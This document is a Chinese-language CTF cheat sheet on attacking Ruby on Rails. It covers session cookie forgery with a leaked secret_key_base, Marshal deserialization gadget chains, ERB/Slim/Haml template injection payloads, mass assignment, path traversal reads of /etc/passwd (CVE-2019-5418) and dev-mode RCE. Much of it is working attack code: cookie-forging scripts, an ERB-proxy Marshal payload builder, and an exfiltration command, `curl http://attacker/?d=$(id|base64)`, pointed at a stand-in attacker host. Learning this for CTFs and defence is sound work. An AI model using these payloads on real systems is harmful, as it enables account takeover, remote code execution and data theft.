---
title: CTF Web - Ruby on Rails 与 Marshal 反序列化
categories: ["web"]
topics:
  - Rails 指纹
  - secret_key_base
  - session cookie 伪造
  - MessageVerifier
  - MessageEncryptor
  - Marshal 反序列化
  - ERB/Slim/Haml 模板注入
  - strong parameters
  - 路径穿越与 render file
  - web-console RCE
signals:
  - Rails
  - Ruby
  - ERB
  - Slim
  - Haml
  - Marshal
  - secret_key_base
  - Gemfile
  - .rb
  - X-Runtime
  - _session_id
  - MessageVerifier
  - credentials.yml.enc
  - better_errors
  - web-console
load_when: 遇到 X-Runtime/Set-Cookie 带 `--` 的站点、Gemfile 或 .rb 源码泄露，怀疑 Rails cookie 伪造、Marshal 反序列化或 ERB 模板注入时。
---

# CTF Web - Ruby on Rails 与 Marshal 反序列化

> **适用版本**: Rails 3.2–7.1, Ruby 2.4–3.3, Marshal 格式 4.8
> **最后更新**: 2026-11-29
> **覆盖**: Rails 指纹、secret_key_base 两条路、MessageVerifier/MessageEncryptor、Marshal gadget、ERB/Slim/Haml、strong parameters、render file
> **参考**: Rails Security Guide, CVE-2019-5418/5420, rails_double_tap, HackTricks Ruby

---

## Table of Contents
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
  - [Rails 指纹与版本判定](#rails-指纹与版本判定)
  - [Cookie 结构与 secret_key_base](#cookie-结构与-secret_key_base)
  - [签名与加密的代码复刻](#签名与加密的代码复刻)
  - [Marshal 反序列化链](#marshal-反序列化链)
  - [模板引擎注入](#模板引擎注入)
  - [参数污染与 Mass Assignment](#参数污染与-mass-assignment)
  - [render file 与路径穿越](#render-file-与路径穿越)
  - [调试页与开发模式 RCE](#调试页与开发模式-rce)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

---

## 识别与 Triage

Ruby 站的指纹比 PHP 含蓄，但只要看头和 Cookie 就能定性。**有 `--` 的 Cookie 几乎一定是 Rails**。

1. `X-Runtime: 0.012345`、`X-Request-Id`、`Server: WEBrick/1.7.0 (Ruby/2.7.4/2021-10-07)`、`Server: Puma`、`X-Powered-By: Phusion Passenger`。
2. `Set-Cookie: _app_session=<base64>--<hmac>`，Rails 4 是 `_session_id`，5.2+ 加密后长度固定且同样带 `--`。
3. 未定义路由：`ActionController::RoutingError`、`No route matches [GET] "/xxx"`、强调色 404 页含 `Rails.root:`。
4. `/rails/info/properties`、`/rails/info/routes`、`/rails/mailers` 在开发模式下直接可读；静态资源为 `/assets/application-<32hex>.js` 或 `/packs/js/application-<hex>.js`（Webpacker）。
5. 泄露面：`Gemfile.lock`、`config/database.yml`、`config/secrets.yml`、`config/credentials.yml.enc` + `config/master.key`、`/log/development.log`。

| 现象 | 推断 | 下一步 |
|------|------|--------|
| Cookie 带 `--` 且能 base64 解出 `\x04\x08` | signed cookie + Marshal | 找 secret_key_base 后伪造 |
| Cookie 解出乱码 | encrypted cookie（Rails 5.2+） | 同样需要 SKB，用 AES-GCM 重写 |
| `/rails/info/properties` 200 | development 环境 | 读 app 名与版本，评估 CVE-2019-5420 |
| 报错页含 IRB 控制台 | web-console/better_errors | 直接执行 Ruby |
| 404 页显示 `RoutingError` | `consider_all_requests_local = true` | 参数错误可触发全堆栈 |

---

## 核心知识点

### Rails 指纹与版本判定

| 入口 | 泄露内容 |
|------|----------|
| `/rails/info/properties` | Rails 版本、Ruby 版本、app 根目录、中间件栈（仅 dev） |
| `/rails/info/routes` | 全量路由，直接找到隐藏 action |
| `X-Runtime` 精度 | 6 位小数 → Rails 默认 `Benchmark` 中间件 |
| `Gemfile.lock` | 精确到 patch 的 gem 版本，用于对 CVE |
| `assets/manifest-*.json` | 构建信息、Sprockets 版本 |
| `config/application.rb` 泄露 | `config.session_store`、`secret_key_base` 来源 |

版本与内存马的对应：`config/initializers/` 里 `Rails.application.config.session_store :cookie_store, key: '_x_session'` 决定 Cookie 名，伪造时 key 必须一致。Rails 5.2 起默认 `:cookie_store` + 加密，4.x 默认仅签名。

### Cookie 结构与 secret_key_base

Rails 的 Cookie 只有两代：

| 代 | 结构 | 依赖 | 伪造难度 |
|----|------|------|----------|
| Rails ≤4.2 | `Base64(Marshal.dump(hash))` + `--` + `HMAC-SHA1` | `secret_token` | 只要 token |
| Rails 5.0–5.1 | 同上，key 改为 `secret_key_base` 派生 | SKB + salt `signed cookie` | 只要 SKB |
| Rails ≥5.2 | `Base64(ciphertext)` + `--` + `HMAC`，AES-256-GCM | SKB + salt `authenticated encrypted cookie` | 要 SKB 且实现 GCM |

SKB 的泄露路径：`config/secrets.yml`（Rails 4）、`config/credentials.yml.enc` 必须配 `master.key`（单独泄露才有用）、`ENV["SECRET_KEY_BASE"]` 出现在 `/proc/self/environ` 或 Docker inspect、`config/initializers/secret_token.rb` 硬编码、CI 日志、镜像层 `docker history`。

拿到 SKB 后不需要 Rails 环境也能签名：`ActiveSupport::MessageVerifier` 的算法是 `HMAC-SHA1`（Rails 5.2+ 为 `SHA256`）+ `Base64.strict_encode64`，分隔符 `--`。

### 签名与加密的代码复刻

```ruby
require 'active_support'
require 'active_support/core_ext'
require 'marshal'

skb = "泄露的 secret_key_base"
verifier = ActiveSupport::MessageVerifier.new(skb, digest: 'SHA256', serializer: Marshal)
cookie = verifier.generate({ "user_id" => 1, "admin" => true })
puts CGI.escape(cookie)
```

加密 Cookie（5.2+）等价实现：

```ruby
key = ActiveSupport::KeyGenerator.new(skb, iterations: 1000)
        .generate_key("authenticated encrypted cookie", 32)
enc = ActiveSupport::MessageEncryptor.new(key, cipher: "aes-256-gcm")
puts CGI.escape(enc.encrypt_and_sign({ "user_id" => 1 }))
```

- `iterations` 缺失或 salt 拼错 → 服务端静默丢弃会话（表现为「登录后立刻掉线」），不报错。
- 加密 Cookie 的 `purpose` 还可细分（`cookie._app_session`），5.2 与 6.0 的派生串不同。
- 只签名不加密的老站，`Marshal.load` 直接吃掉明文，比加密站好打得多。

### Marshal 反序列化链

`Marshal.load` 触发 `marshal_load` / `_load`，只要找到「构造时副作用」的类即可 RCE。

| 链 | 组成 | 适用 |
|----|------|------|
| ERB 代理 | `ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy` + `ERB` | Rails 4.x–5.x，`rails_double_tap` 默认 |
| 文件写入 | `Gem::Requirement` → `Gem::Package::TarReader` → `Gem::Installer` | Ruby 2.x 通用，写文件后触发 |
| 命令执行 | `Gem::Requirement` 变体 / `Net::WriteAdapter` + `Gem::RequestSet` | 依赖具体 Ruby 小版本 |
| 反序列化入口 | `Marshal.load(cookies[:x])`、`Rails.cache.fetch`、`ActiveJob` 参数 | 任意可控点 |

ERB 代理的语义是「让 `@instance` 的 `@method` 方法被调用」，把 `@instance` 置为 `ERB.new("<%= \`id\` %>")`、`@method` 置为 `:result`，反序列化即执行。`DeprecatedInstanceVariableProxy` 在 Rails 6 后行为变化，需换 `ActiveSupport::Deprecation::MethodProxy` 或直接用文件写入链——**版本差异必须实测，社区 payload 不能照抄**。

用户可控 Marshal 的三个常见入口：`cookies.encrypted[:data]` 被 `Marshal.load`、`Rails.cache` 反序列化（Redis/Memcached 可写时）、`ActiveJob` 的 `arguments`（Sidekiq/Resque 队列可控）。

### 模板引擎注入

Rails 本身不会把用户输入当模板，但以下写法会：

| 引擎 | 探测 payload | RCE |
|------|--------------|-----|
| ERB | `<%= 7*7 %>` → 49 | `<%= system("id") %>`、`<%= \`id\` %>` |
| Slim | `= 7*7` | `= \`id\`` |
| Haml | `#{7*7}` | `#{`id`}` |
| Liquid | `{{ 7 | times: 7 }}` | 受限，可读 `{{settings}}` |

触发点：`ERB.new(params[:tpl]).result(binding)`、`render inline: params[:tpl]`、邮件模板预览、PDF 生成（`wicked_pdf` 渲染用户 HTML）。`binding` 决定了可用变量，报错 `undefined local variable` 说明注入了但上下文不对。

判断是不是真 SSTI：改 payload 让输出变化（`<%= 6*7 %>` → 42），再试 `File.read("/etc/passwd")`——`render inline:` 默认允许任意 Ruby。

### 参数污染与 Mass Assignment

| 版本 | 机制 | 绕过 |
|------|------|------|
| Rails 3 | `attr_accessible` 白名单 | 不在白名单的字段被静默丢弃，改 `attr_protected` 缺失的模型 |
| Rails 4+ | strong parameters `permit(:name)` | `permit!`、嵌套 `user[admin]`、`_json` 后缀 |
| 任意 | `Model.new(params[:user])` 老代码 | 直接传 `user[role]=admin` |

高阶技巧：`params.require(:user).permit(:name)` 遇到 `user[name]=x&user[admin]=1` 时 `admin` 被丢弃，但若控制器里写 `params[:user].permit!` 或 `User.new(params[:user].to_unsafe_h)` 就全通。Rails 5 的 `ActionController::Parameters` 默认不再继承 `Hash`，`to_h` 被移除，老 exploit 会报 `NoMethodError`，要改 `to_unsafe_h`。

JSON 请求体同样走参数解析：`Content-Type: application/json` 发送 `{"user":{"admin":true}}`，很多控制器只对表单做了过滤。

### render file 与路径穿越

```ruby
render file: "#{Rails.root}/public/#{params[:name]}"   # 绝对路径才允许
send_file params[:file]                                  # 直接穿越
send_data File.read(params[:p]), filename: "x"
```

- `render file:` 在 Rails 5+ 要求绝对路径，但拼进用户输入依然可穿：`?name=../../../../etc/passwd`。
- `send_file` 有 `root:` 参数时才会做 `File.expand_path` 校验，缺省即任意读。
- **CVE-2019-5418**：`render file:` 对 `Accept` 头做 format 解析，构造 `Accept: ../../../../../../etc/passwd{{` 可读任意文件，所有版本受影响，2019-03-13 公告；利用前提是控制器存在 `render file: params[...]` 类写法。
- 修复后仍可试 `%2e%2e%2f`、`..%5c`、`file://`、绝对路径 `/etc/passwd`。

### 调试页与开发模式 RCE

| 组件 | 触发 | 利用 |
|------|------|------|
| web-console | 异常页底部终端 | 仅 `127.0.0.1`/`::1` 白名单，伪造 `X-Forwarded-For: 127.0.0.1` 常可绕 |
| better_errors | 异常页 + `binding_of_caller` | 页面内 REPL，直接 `system("id")` |
| Rails 4 默认 dev | `config.consider_all_requests_local` | 全堆栈含源码与变量值 |
| `secret_key_base` 派生 | CVE-2019-5420，dev 下由 app 名推导 | 猜出 SKB → 伪造 Cookie → Marshal RCE |

CVE-2019-5420（影响 6.0.0.X、5.2.X 的开发模式）：app 名可从 `/rails/info/properties`、错误页标题、`X-Request-Id` 附近的 HTML 拿到，SKB 由固定规则派生，公开 Metasploit 模块 `rails_double_tap` 已实现「枚举 app 名 → 推导 SKB → 伪造 Cookie → 触发 Marshal」。CTF 里 app 名常直接写在题目描述中。

---

## 攻击链与解题流程

**Step 1 定性**：`curl -i http://target/` 看 `X-Runtime`、`Server`、`Set-Cookie`；`/rails/info/properties` 是否 200。

**Step 2 摸源码**：`/Gemfile.lock`、`/config/database.yml`、`/.git/`、`/log/development.log`、`/config/credentials.yml.enc` + `/config/master.key`。

**Step 3 选路**：

| 已有条件 | 路线 |
|----------|------|
| SKB + signed cookie | `MessageVerifier` 伪造 admin 会话 |
| SKB + encrypted cookie | `MessageEncryptor` AES-GCM 重写 |
| 可控 Marshal 输入 | 直接打 gadget，不需要 SKB |
| 只读源码里的 ERB 拼接 | SSTI 一步 RCE |
| dev 模式 + 未知 SKB | CVE-2019-5420 推导 |

**Step 4 伪造**：本地 `ruby` 起 `active_support`，按上一节生成 Cookie，注意 key 名与 `session_store` 一致。

**Step 5 投递**：

```http
GET /admin HTTP/1.1
Host: target
Cookie: _app_session=BAh7BkkiD3Nlc3Npb25faWQGOgZFVE...--a1b2c3d4e5f6...
```

**Step 6 验证与回显**：能进 admin 页即成功；要命令回显就写 `Marshal` 链执行 `curl http://attacker/?d=$(id|base64)`，Ruby 里用 `IO.popen("id").read` 或 `` `id` ``。

| 现象 | 原因 | 处理 |
|------|------|------|
| Cookie 被重置 | HMAC 不对/salt 错 | 对 `iterations` 与 salt 字符串 |
| `undefined class/module` | 目标缺该类 | 换 gadget 或确认 gem 版本 |
| 500 且无堆栈 | production 屏蔽 | 看响应长度差异做盲判 |
| 登录后立刻掉线 | 加密 Cookie 解不开 | `purpose`/cipher 不对 |

---

## 常见变体与绕过

- **Cookie 名不同**：`_session_id`、`_myapp_session`、自定义 `session_store` key，抓 Set-Cookie 复制。
- **`secret_token` 老站**：Rails 3 只有 `secret_token` 无 SKB，`MessageVerifier.new(token)` 即可。
- **只签名 Cookie 里套 Marshal**：直接构造 `Marshal.dump` 的 ERB 代理，无需伪造身份。
- **`render inline:` 被过滤 `<%`**：试 `%>` 变体、`${}`（Slim）、`#{}`（Haml）、二次编码。
- **WAF 拦 base64**：Cookie 允许 `%2B` 编码；或改 `Cookie: _app_session="..."` 加引号。
- **MultiJson/JSON 解析**：`Content-Type: application/json` 走 `ActiveSupport::JSON`，`$type` 不生效但 mass assignment 生效。
- **Sidekiq Web**：`/sidekiq` 无鉴权时可读队列，内含 `ActiveJob` 序列化参数，是找 Marshal 入口的捷径。

---

## 工具与脚本模板

**本地起环境复刻签名**：

```bash
gem install activesupport
ruby -e 'require "active_support/all"; require "cgi"
skb = ARGV[0]
v = ActiveSupport::MessageVerifier.new(skb, digest: "SHA256", serializer: Marshal)
puts CGI.escape(v.generate({"user_id"=>1,"admin"=>true}))' "$SKB"
```

**Cookie 解码**：

```python
import base64
raw = "BAh7Bkki..."          # 去掉 -- 之后的 HMAC
print(base64.b64decode(raw + "=" * (-len(raw) % 4)))
```

**Marshal 构造**（Ruby 侧）：

```ruby
erb = ERB.new("<%= `id` %>")
proxy = ActiveSupport::Deprecation::DeprecatedInstanceVariableProxy.new(erb, :result)
puts [Marshal.dump({ "user_id" => proxy })].pack("m0")
```

其他：`rails console` 直接 `Rails.application.message_verifier(:signed_id).generate(...)`；`rails routes` 找隐藏端点；Burp 的 `Ruby Marshal` 插件可视化编辑；`marshal-dump` gem 离线反序列化。

---

## 易错点与验证

1. `Marshal.dump` 的对象图必须自底向上构造，顺序错会得到 `ArgumentError` 而非 RCE。
2. `DeprecatedInstanceVariableProxy.new(erb, :result)` 三个参数含义是 `(instance, method, var)`，写错就调用不出 `result`。
3. Rails 5.2+ 的 Cookie 是 `encrypt_and_sign`，只 `generate` 会得到 500。
4. `_session_id` 与 `_app_session` 混用，服务端当新会话，表现为「没报错但没登录」。
5. `iterations: 1000` 是默认值，改成 1 或漏掉时 GCM 解出的明文错位。
6. ERB 里用双引号包裹的 `#{}` 会被外层先插值，测试时用单引号。
7. `binding` 上下文缺 `params` 时 SSTI 能算数却读不到文件，换 `Kernel#system`。
8. 打 Marshal 前先确认入口真的 `Marshal.load`（`Marshal.load` 与 `YAML.load` 的 gadget 不通用）。

验证顺序：Cookie 能被服务端接受（不再重置）→ 身份字段生效（进 admin）→ 代码执行（外带或写文件）。

---

## 进阶方向

- **Universal gadget**：`Gem::Requirement`/`Gem::Installer` 系列可做到「不依赖 Rails 的任意文件写入」，配合 Cron/模板目录落地 shell。
- **加密 Cookie 的用途细粒度**：Rails 用 `purpose:` 隔离不同 Cookie，同一 SKB 不能跨用途复用。
- **ActiveJob/Redis**：能写 Redis 就能投递 `Marshal` 载荷，绕过 HTTP 层所有校验。
- **Ruby 3.x 变化**：`Marshal` 对部分类加了限制，老 payload 会报 `undefined class`，需在本机同版本验证。
- **源码审计**：`grep -rn "Marshal.load\\|YAML.load\\|render inline\\|send_file" app/ lib/` 是 Ruby 项目最快的一条扫描。

---

## 参考来源

- [Rails Security Guide](https://guides.rubyonrails.org/security.html) — 访问于 2026-11-29
- [CVE-2019-5418 — Action View File Content Disclosure (oss-security)](https://openwall.com/lists/oss-security/2019/03/13/5) — 访问于 2026-11-29
- [CVE-2019-5420 — Possible RCE in development mode](https://groups.google.com/g/rubyonrails-security/c/IsQKvDqZdKw) — 访问于 2026-11-29
- [Metasploit — rails_double_tap](https://github.com/rapid7/metasploit-framework/blob/master/modules/exploits/multi/http/rails_double_tap.rb) — 访问于 2026-11-29
- [HackTricks — Ruby Tricks](https://hacktricks.wiki/en/network-services-pentesting/pentesting-web/ruby-tricks.html) — 访问于 2026-11-29
- [Ruby 官方文档 — Marshal](https://docs.ruby-lang.org/en/master/Marshal.html) — 访问于 2026-11-29
- [Rails API — ActiveSupport::MessageVerifier](https://api.rubyonrails.org/classes/ActiveSupport/MessageVerifier.html) — 访问于 2026-11-29
- [Rails Guides — Strong Parameters](https://guides.rubyonrails.org/action_controller_overview.html#strong-parameters) — 访问于 2026-11-29
